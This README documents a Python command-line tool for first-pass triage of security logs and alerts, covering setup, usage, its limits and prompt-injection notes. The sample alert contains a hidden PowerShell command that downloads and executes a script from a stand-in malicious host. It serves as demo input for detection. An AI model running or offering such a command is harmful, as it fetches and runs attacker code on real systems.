# Incident / Log Triage AI Agent

A command-line tool that gives one log or alert a quick first look. Keyword rules assign a
severity and category, regular expressions pull out indicators, and an OpenAI model can
optionally write a short analysis.

## What to expect

- **Severity, category and confidence come from simple keyword rules**, not from AI. They
  do not understand context: "no malware found" still counts as `malware`. The confidence
  is a fixed score per rule, not a measured probability.
- **The AI part is one model call**, not an autonomous agent. It explains the log and
  suggests actions. It cannot change the severity shown above it.
- Indicators are candidates to check. Code such as `Net.WebClient` can look like a domain.
- One log per run. There is no streaming, correlation between alerts or threat-feed lookup.

Use it to speed up reading, not to decide whether an incident is real.

## Setup

Requires Python 3.10+. An OpenAI API key is only needed for the AI analysis, which is a
paid call.

```bash
git clone https://github.com/laithabusaleem/incident-triage-agent.git
cd incident-triage-agent
python -m venv venv
source venv/bin/activate  # Windows: venv\Scripts\activate
pip install -r requirements.txt
cp .env.example .env      # optional: add your OPENAI_API_KEY
```

## Usage

```bash
python -m src.triage                      # paste a log, then Ctrl+D (Windows: Ctrl+Z, Enter)
python -m src.triage -f alert.json        # text or JSON file, read as UTF-8
python -m src.triage -f alert.log --no-ai # rules only, nothing leaves your machine
```

Example, using `--no-ai` on this log:

```
[ALERT] Process: C:\Windows\System32\powershell.exe
Parent: explorer.exe
Command Line: powershell -nop -w hidden -c "IEX(New-Object Net.WebClient).DownloadString('http://malicious.com/script')"
Source IP: 192.168.1.100
```

```
SEVERITY: HIGH (rules)
CATEGORY: Unknown Incident
CONFIDENCE: 0.90
IPS: 192.168.1.100
DOMAINS: Net.WebClient, malicious.com
PROCESSES: explorer.exe, powershell.exe
URLS: http://malicious.com/script
```

The exit code is 0 on success, 1 for empty input and 2 if the AI call fails. The rule
result is printed in that last case too.

## Security notes

- Logs often contain text an attacker controls. The log is sent to the model as JSON data,
  separate from the instructions, and the model is told to ignore instructions inside it.
  This reduces prompt injection but does not prevent it: the AI analysis can still be
  misled. The rule-based lines cannot be changed by the model.
- Without `--no-ai`, up to 20,000 characters of the log go to OpenAI. Remove secrets and
  personal data first.
- Terminal escape sequences are removed from output.

## Structure

- `src/parser.py`: cleaning, JSON decoding and indicator extraction
- `src/classifier.py`: severity and category rules
- `src/agent.py`: prompt and model call
- `src/triage.py`: command line

## Tests

```bash
pip install -r requirements-dev.txt
python -m pytest
```

Tests are offline: the model is stubbed.
